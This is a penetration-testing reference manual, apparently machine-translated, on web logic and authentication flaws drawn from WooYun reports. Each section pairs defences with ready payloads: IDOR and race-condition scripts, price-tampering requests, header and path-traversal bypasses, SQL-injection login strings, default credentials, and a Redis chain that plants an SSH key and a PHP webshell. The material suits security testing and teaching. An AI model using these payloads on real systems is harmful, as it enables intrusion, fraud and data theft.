# Web Logic and Authentication Security

>**Source**: Based on the extraction of 88,636 real vulnerabilities from the WooYun vulnerability database, this dataset covers two major categories: logical flaws (8,292) and unauthorized access (14,377).
>**Purpose**: A Practical Reference Manual for Identifying Logical Vulnerabilities and Bypassing Authentication in Web Application Security Testing

---

## I. Unauthorized Access Vulnerabilities

### 1.1 The Nature of the Vulnerability

The root cause of the privilege escalation vulnerability is the lack or incompleteness of**authorization validation**—specifically, the server does not verify whether the requester possesses the corresponding permissions for each resource operation.

| Type | Definition | Root Cause | Risk Level |
|------|------|------|----------|
| Horizontal privilege escalation | Cross-boundary access between users at the same level | Unverified resource ownership | High |
| Vertical privilege escalation | Performing high-privilege operations with low-privilege access | Role-based permissions not validated | Severe |

### 1.2 Horizontal Privilege Escalation (IDOR)

**High-frequency scenarios and modes of utilization**:

```
Scenario 1: ID traversal — auto-incrementing IDs make IDs predictable.
GET /address/edit/?addid=100001  → Your address
GET /address/edit/?addid=100002  → Another person's address (exceeding authorized permissions)

Scenario 2: Resource substitution attack — modification operations lack ownership verification.
account numberACreate an invoiceID=1001 → When Account B modifies the record, ID=1001 → Invoice A is overwritten.

Scenario 3: API parameter iteration — the interface only validates login credentials and does not verify permissions.
/personal/center/family/{id}/edit → Replacing an ID could lead to the leakage of other people's information.
```

**Test Method**:
1. Capture the ID parameters (such as uid, orderId, addid, etc.) in normal requests.
2. Replace it with the ID of another user and observe the response.
3. Automated traversal (using Burp Intruder or a script)
4. Focus on the four types of operations: addition, deletion, modification, and querying; modification and deletion pose the greatest risks.

```python
# The IDOR Automated Detection Approach
def idor_test(base_url, param_name, id_range, session_cookie):
    for id in range(id_range[0], id_range[1]):
        resp = requests.get(
            f"{base_url}?{param_name}={id}",
            cookies={"session": session_cookie}
        )
        if resp.status_code == 200 and "Characteristics of sensitive data" in resp.text:
            print(f"[!] IDOR: {param_name}={id}")
```

**Privilege Escalation Test Matrix**:

| Operation Type | Testing Method | Risk Level |
|----------|----------|----------|
| View | Replace Resource ID | Medium |
| Modify | Replace resource ID + data | High |
| Delete | Replace Resource ID | Severity |
| Create | Replace owner user ID | High |

### 1.3 Vertical Privilege Escalation

**Core utilization method**:

```http
# An ordinary user alters the role identifier when modifying their personal information.
POST /updateUser HTTP/1.1
user.aid=3&user.name=test   # aid=3 Regular User

# Modified to administrator.
POST /updateUser HTTP/1.1
user.aid=1&user.name=test   # aid=1 Super Administrator
```

**Key inspection points**:
- Role ID enumeration: Typically, 1 = super administrator, 2 = administrator, 3+ = regular user.
- Test role switching: Modify the role identifiers in the request (role/aid/type/level).
- A low-privilege account directly accesses the administrator interface URL.
- Tampered permission identifier: `isAdmin=0->1`, `role=user->admin`

### 1.4 Defensive Measures

- Mandatory ownership verification before accessing resources: `WHERE id=? AND user_id=active user`
- Use UUIDs instead of auto-incrementing IDs to prevent enumeration attacks.
- Audit logs for sensitive operation records
- Implement the principle of least privilege and enforce authentication for each backend API endpoint.
- Centralized management of permission validation logic (middleware/interceptors)

---

## II. Payment Logic Vulnerabilities

### 2.1 The Nature of the Vulnerability

The core issue in the payment vulnerability is the**misconfiguration of the trust boundary**—sensitive logic, such as price calculation, was implemented on the client side, while the server side did not perform independent validation.

```
security model: Untrusted zone (client) -> Trust boundary-> Trusted zone (server)
Incorrect implementation: The price submitted by the client is accepted directly as the factual basis.
Correct implementation: The client provides only the product ID; the server independently queries the price and performs the calculation.
```

### 2.2 Common Scenarios and Utilization Techniques

**Scenario 1: Directly tampering with the amount**

```http
# Original request
POST /order/create HTTP/1.1
{"productId":"12345","quantity":1,"price":299.00}

# Tampered request
POST /order/create HTTP/1.1
{"productId":"12345","quantity":1,"price":0.01}
```

**Scenario 2: Abuse of coupon/discount logic**

```
1. Purchase Product A (¥59) to trigger the "Exchange for B after spending at least ¥59 (¥5.9)" offer.
2. Place an order for A+B and pay 64.9 yuan.
3. Discontinue Product A and retain only Product B.
4. Product B, originally priced at 21 yuan, was actually purchased for 5.9 yuan.

Testing approach: partial cancellation after combining orders; returns following the use of coupons; refunds following the redemption of loyalty points.
```

Scenario 3: Mining virtual currency**
- Earn points by registering and promoting the service-> Brute-force crack CAPTCHAs to perform batch registrations-> Redeem points for physical rewards

**Scenario 4: Quantity/Negative Number Attack**
- `count=1 -> count=-1` (a negative number results in a refund)
- `price=100 -> price=-100` (negative amount)

### 2.3 Systematic Testing Methods

```
Phase 1: Parameter fingerprinting identification
  - Order creation interface for packet capture
  - Identify price parameters (price/amount/total/cost/discount)
  - Determine the parameter type (integer, floating-point, or string).

Phase 2: Boundary Value Testing
  - Minimum value: 0, 0.01
  - Negative numbers: -1, -100, -0.01
  - Format: Scientific notation (1e-10), JSON nesting
  - Precision: floating-point overflow, rounding errors

Phase 3: Logical Bypassing
  - Parameter redundancy: Submitting multiple `price` parameters
  - Parameter override: price is raised first, then lowered.
  - Stackable coupons: dual manipulation through price and discount adjustments
  - Partial cancellation/return after combining orders

Phase 4: Validation of each stage in the payment process
  - Order creation → Check the order amount
  - Payment redirect → Verify the payment amount
  - Payment callback → forging the callback signature
  - Refund Process-> Verify the refund amount
```

**Advanced Usage Tips**:

```python
# Price tampering + concurrent competition
import threading
def create_order():
    requests.post("/order/create", json={"price":0.01,"productId":"premium"})
threads = [threading.Thread(target=create_order) for _ in range(50)]
for t in threads: t.start()
```

```http
# Parameter pollution: Some frameworks handle duplicate parameters.
POST /order/create?price=299.00&price=0.01

# Type conversion bypass
{"price":"0.01"}     alphabetic string
{"price":1e-10}      scientific notation
{"price":null}       NULLinjection
```

### 2.4 Defensive Measures

```
Layer 1 input validation: Only product IDs are accepted; prices are not accepted. The amount must be a positive number with a maximum of two decimal places.
Layer 2 business logic: The server independently calculates the price; when the price deviates from the threshold, the transaction is rejected or subjected to manual review.
Layer 3 Data integrity: Order signing (HMAC) to prevent tampering; timestamps to prevent replay attacks; idempotency to prevent duplicate processing.
Layer 4 Payment verification: callback amount = order amount; strict state machine; end-to-end audit logs.
```

---

## III. Password Reset Vulnerability

### 3.1 The Nature of the Vulnerability

The essence of the password reset vulnerability lies in the breakdown of the**authentication chain**—specifically, in the failure to correctly bind the user's identity at some stage of the reset process.

### 3.2 The Four Major Vulnerability Patterns

**Mode A: Verification code echo leakage**

```http
POST /sendSmsCode HTTP/1.1
phone=13888888888

# The response directly contains the CAPTCHA code.
{"code":0,"data":{"verifyCode":"123456"}}
```

Detection method: Intercept the response packet containing the verification code sent, and search for 4–6 digits.

**Mode B: Unlinking the verification code from the user**

```
1. Use your own mobile phone number to receive verification code A.
2. Initiate a password recovery process for the target account.
3. Complete verification using CAPTCHA A (user identity not yet linked).
Root cause: The verification code only checks its validity; it does not verify which user it belongs to.
```

Mode C: The reset steps may be skipped if Mode B is used.

```
normal: Enter account-> Authentication-> Reset password-> Complete
attack: Enter account details-> [Skip] -> Go directly to the password reset page

Implementation approach:
1. Analyze the front-end JavaScript code to identify the URLs for each step.
2. Directly access the URL from Step 3.
3. F12 DOM modification: Hide the verification step and display the reset step.
```

**Mode D: Voucher parameters are controllable**

```http
POST /resetPassword HTTP/1.1
username=victim&newPassword=hacked123
# Vulnerability: The `username` parameter comes from the client and can be manipulated to represent any user.
```

### 3.3 Testing Process

```
Initiate password reset
  +-- Packet capture analysis of the response-> Does it contain a CAPTCHA? -> Pattern A
  + --Analysis and Validation Process
  |     +-- Multi-step → Attempt to skip intermediate steps → Mode C
  |     +-- Single-step-> Check parameter binding
  |           +-- User ID controllable → Parameter tampering → Mode D
  |           +-- Binding Session → Session Stability Testing
  + --CAPTCHA mechanism
        +-- Whether the CAPTCHA is linked to the user-> Mode B
        +-- Can the CAPTCHA be brute-forced (with no frequency restrictions)?
        + --Is the verification code time-sensitive?
```

### 3.4 Defensive Measures

- Bind the verification code to the user's session and verify ownership.
- The verification code is valid for a single use only and expires after 60 seconds.
- The reset token is single-use and non-predictable.
- End-to-end service-side status validation; skipping steps is prohibited.
- Five consecutive failed attempts will trigger a lockout; prevents forced entry.

---

## IV. Business Logic Deficiencies

### 4.1 Nature of the Vulnerability

Root cause matrix for business logic defects:

| Level | Defect Type | Typical Manifestation |
|------|----------|----------|
| Business Layer | Process Design Defects | Steps can be skipped; states can be forged |
| Interface layer | Excessive reliance on parameter trust | Client-side validation; no server-side verification |
| Authentication Layer | Credential Management Vulnerabilities | Token Leakage, Session Fixation |
| Authorization Layer | Ambiguous Permission Boundaries | Horizontal/Vertical Privilege Escalation |

### 4.2 Bypassing CAPTCHA Verification

**Method 1 to bypass: The verification code does not refresh**
- After a login attempt fails, the verification code does not refresh automatically; the same verification code can be reused.
- Usage: Manually identify the verification code once, then use brute-force password cracking with the fixed verification code.

**Method 2 to bypass the verification code: the verification code can be brute-forced.**
- 4–6 consecutive digits, with no restrictions on the number of occurrences or frequency.
- Blasting space: 10,000–1,000,000; with 30 threads, completion takes approximately 30 seconds.

**Bypass Method 3: Front-end validation**
- The verification code is validated only on the frontend using JavaScript; bypassing it is possible by removing the frontend validation code or by directly calling the API endpoint.

**CAPTCHA Security Checklist**:
- Whether the verification code is leaked in the response
- Whether it is bound to the session/user
- Is there a time limit (recommended duration: 60 seconds)?
- Should a failed verification trigger an automatic refresh?
- Are there any frequency restrictions? (It is recommended that the frequency not exceed 5 times per minute.)
- Is the complexity level sufficient? (It is recommended to use a combination of six letters and numbers.)

### 4.3 Race Condition

Applicable scenarios: coupon redemption, point redemption, inventory deduction, and balance-based payments.

```python
import threading, requests
def redeem():
    requests.post("/redeem", data={"points":1000, "item":"iPhone"})

# The operation was performed concurrently 100 times, with multiple attempts to redeem the same point balance.
threads = [threading.Thread(target=redeem) for _ in range(100)]
for t in threads: t.start()
```

Root cause: Checking the balance and deducting from the balance are not atomic operations; in a concurrent environment, the check operation may be performed multiple times.

### 4.4 Systematic Approaches to Parameter Tampering

| Parameter type | Direction of tampering | Example |
|----------|----------|------|
| User ID | Replace with another user | uid=1001->1002 |
| Amount | Decrease/Reset to Zero/Negative Value | price=100->0.01 |
| Quantity | Negative number | count=1->-1 |
| Status | Invert Boolean value | isPaid=false->true |
| Role | Elevate privileges | role=user->admin |
| Time | Extended validity period | expireTime->2099-12-31 |

### 4.5 Reverse Analysis Method for Business Processes

```
Step 1: Draw a complete business process flowchart.
Step 2: Identify the validation points in each stage.
step3: Evaluate whether it is possible to bypass the validation (front-end/back-end? Can it be replayed? Are the parameters controllable?)
Step 4: Design test cases to bypass the system

instance(Password Reset Process):
[Enter your account details] -> [Send verification code] -> [authentication] -> [Set a new password]
     |              |              |              |
  Account enumeration, CAPTCHA leakage, step skipping, parameter tampering
```

### 4.6 Principle of Defense

-**Server-side authority**: All validations are performed on the server side; front-end validation is solely for UX purposes.
-**Atomic operation**: Critical business operations (charge deductions/inventory management) use transactions + locks.
-**State Machine**: The business process advances strictly according to the state machine; stepping over any state is not permitted.
-**Replay Prevention**: Idempotent design of key interfaces; requests include timestamps and signatures.

---

## V. Bypassing Authentication

### 5.1 The Nature of the Vulnerability

The core issue underlying the bypass of authentication is the breakdown of the**trust chain**: the system erroneously trusts an identity assertion originating from an untrusted source.

### 5.2 Cookie/Session Forgery

```
# Obtain identity by directly writing to a cookie
GET /registeruser/CookInsert?userAccount=admin&inner=1
-> Write the "admin" identity to the cookie to directly obtain the administrator session.

# The identity identifier in the cookie is predictable.
Cookie: admin=true; userId=1
-> You can switch identities simply by modifying the Cookie value.
```

JWTbypass:

| Technology | Payload |
|------|---------|
| Empty Algorithm | alg: none |
| Weak keys | Brute-force attack on HS256 keys |
| Algorithm obfuscation | RS256 converted to HS256, using a public key for signing |

### 5.3 Response Tampering Bypass

```
normal: Request for verification-> {"status":"0","msg":"Invalid CAPTCHA code."} -> Stay Verification Page
attack: Request for verification-> Intercept response-> be revised as{"status":"1","msg":"success"} -> Proceed to the next step
```

Applicable conditions: The client controls the flow based on the response status; subsequent steps on the server side do not perform re-validation.

### 5.4 IP Spoofing/Header Bypassing

```http
# Common HTTP headers used to bypass IP whitelists
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
X-Remote-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
Host: localhost
```

### 5.5 Path Bypassing

```
# Case sensitivity confusion
/ADMIN/  /Admin/  /aDmIn/

# URL encoding bypass
%2e%2e%2f = ../
%252e%252e%252f = ../ (Dual coding)

# Truncation of empty bytes
../../../etc/passwd%00.jpg

# Add a suffix to bypass the restriction.
/admin -> /admin/  /admin;.js  /admin%23
```

### 5.6 Unauthorized Access to the Backend System

Unauthorized high-frequency paths:

```
# Webmiddleware
/console/              (WebLogic)
/manager/html          (Tomcat)
/jmx-console/          (JBoss)
/actuator/env          (Spring Boot)
/actuator/heapdump     (Spring Boot, (may leak passwords)

# API interface
/swagger-ui.html       (APID)
/api-docs              (APID)
/api/configs           (Configuration leakage)

# Debugging/Management
/admin/index.jsp
/phpMyAdmin/
/druid/index.html      (Druidsupervisory control)
```

Quick scan for weak passwords in middleware:

| Middleware | Common Weak Passwords |
|--------|-----------|
| Tomcat | admin:admin, tomcat:tomcat |
| WebLogic | weblogic:weblogic, weblogic:12345678 |
| JBoss | admin: admin (or unauthenticated) |

### 5.7 Unauthorized Access to Databases/Services

| Service | Port | Verification Command | Exploitation Method |
|------|------|----------|----------|
| Redis | 6379 | `redis-cli-h IP info` | Write SSH public key/Webshell/scheduled tasks |
| MongoDB | 27017 | MongoDB IP: 27017 | Unauthenticated direct connection; export all data |
| Elasticsearch | 9200 | `curl IP:9200/_cat/indices` | Read index data |
| Memcached | 11211 | `echo stats`, `nc IP 11211` | Data breach |
| Docker API | 2375 | curl IP: 2375/info | Container escape/RCE |

Redis unauthenticated exploitation chain (high-risk):

```bash
redis-cli -h target
# Write the SSH public key
config set dir /root/.ssh/
config set dbfilename authorized_keys
set x "\n\nssh-rsa AAAA...\n\n"
save

# Writing a webshell
config set dir /var/www/html/
config set dbfilename shell.php
set x "<?php system($_GET['c']);?>"
save
```

### 5.8 Session Bypass

```
# Session ID leakage (logs/URLs)
/logs/ctp.log -> Includes Session ID-> Use directly

# Session fixation attack
Forcing the user to use the Session ID specified by the attacker

# Session prediction
time stamp/The weakness in sequential number generationSession -> The next session can be predicted.
```

### 5.9 Universal Password (SQL Injection Login)

```
user name: ' or 1=1--
Password: Any value is acceptable.

Username: admin'--
Password: Any value is acceptable.
```

### 5.10 Authentication Bypass Test Checklist

| Test Item | Method | Tool |
|--------|------|------|
| Cookie spoofing | Modification of user identification fields | BurpSuite |
| Fixed Session | Reusing Another's Session | Packet-Capture Tool |
| Response Tampering | Modification of the HTTP status code | BurpSuite |
| IP spoofing | Adding X-Forwarded-For | curl/Burp |
| Bypassing at the frontend | Modifying JS logic | DevTools |
| JWT tampering | Null algorithm/weak keys | jwt.io/hashcat |
| Path bypass | Case sensitivity/encoding/truncation | Manual + dictionary |
| Weak passwords | Default credential attempts | Hydra |
| SQL injection login | universal password | manual |

### 5.11 Defensive Measures

| Level | Measures |
|------|------|
| Network | Internal network services are not exposed to the public network; access is provided via VPN or a bastion host |
| Authentication | Enforce complex passwords, disable default accounts, enable MFA |
| Authorization | Each backend API endpoint validates permissions in accordance with the principle of least privilege |
| Session | The SessionID is regenerated after login; HttpOnly + Secure |
| Monitoring | Alerts for abnormal logins, locking after a certain number of failed attempts, and log auditing |
| Hardening | Disable the debugging interface and remove the default management page |

---

## VI. Systematic Testing Framework

### 6.1 Four-Stage Testing Method

```
Phase 1: Intelligence Collection
  - Enumerate all functional points and interfaces.
  - Draw a business process flowchart
  - Detect sensitive operations (payments, resets, permission changes)
  - Determine the controllability of the parameters

Phase 2: Threat Modeling
  - Analyze the input parameters and trust boundaries of each interface.
  - Mark server-side vs client-side validation
  - Construct an attack tree (categorized by privilege escalation, payment, and authentication)
  - Priority ranking (high impact × high likelihood)

Phase 3: Vulnerability Verification
  - Test each item in order of priority.
  - Record the PoC (request/response screenshots)
  - Assess the scope of impact (data volume/user count/amount involved)

Phase 4: Report Output
  - Vulnerability Description + Reproduction Steps
  - Root cause analysis + impact assessment
  - Repair Recommendations (Short-term + Long-term)
  - Risk Rating (CVSS)
```

### 6.2 Quick Reference to High-Frequency Vulnerability Patterns

| Vulnerability pattern | Detection signal | Rapid verification method |
|----------|----------|-------------|
| IDOR | URL/parameters contain an auto-incrementing ID | Replace the ID to see whether data belonging to another user is returned |
| Amount tampering | Request contains price/amount | Change it to 0.01 and observe the order |
| CAPTCHA echo | Capture packets after sending the CAPTCHA code | Search for a sequence of 4–6 digits in the response |
| Skip step | Multi-step process | Directly access the URL for the next step |
| Response to tampering | The client redirects based on the status | Change status=1 to see whether access is granted |
| Unauthorized backend | Directory scanning reveals the management path | Attempt direct access to determine whether login is required |
| Weak password | Detected login page | Attempting default credentials such as "admin/admin" |
| Conditional competition | Balance/inventory/voucher operations | Send 50+ concurrent requests and observe whether multiple deductions occur |

### 6.3 Recommended Practical Tools

| Tool | Primary Purpose | Applicable Scenarios |
|------|----------|----------|
| BurpSuite | Traffic interception, parameter manipulation, replay | A core tool for all scenarios |
| Postman | API testing, batch requests | Interface logic testing |
| Hydra | Password brute-forcing | Weak passwords/credential stuffing |
| OWASP ZAP | Automated scanning | Initial findings |
| Custom Scripts | Concurrent Testing, ID Enumeration | Race Conditions/IDOR |

---

* Document version: v1.0*
* Data source: WooYun vulnerability database (88,636 entries): logical flaws (8,292 entries) + unauthorized access (14,377 entries)*
* Generation date: 2026-02-06*
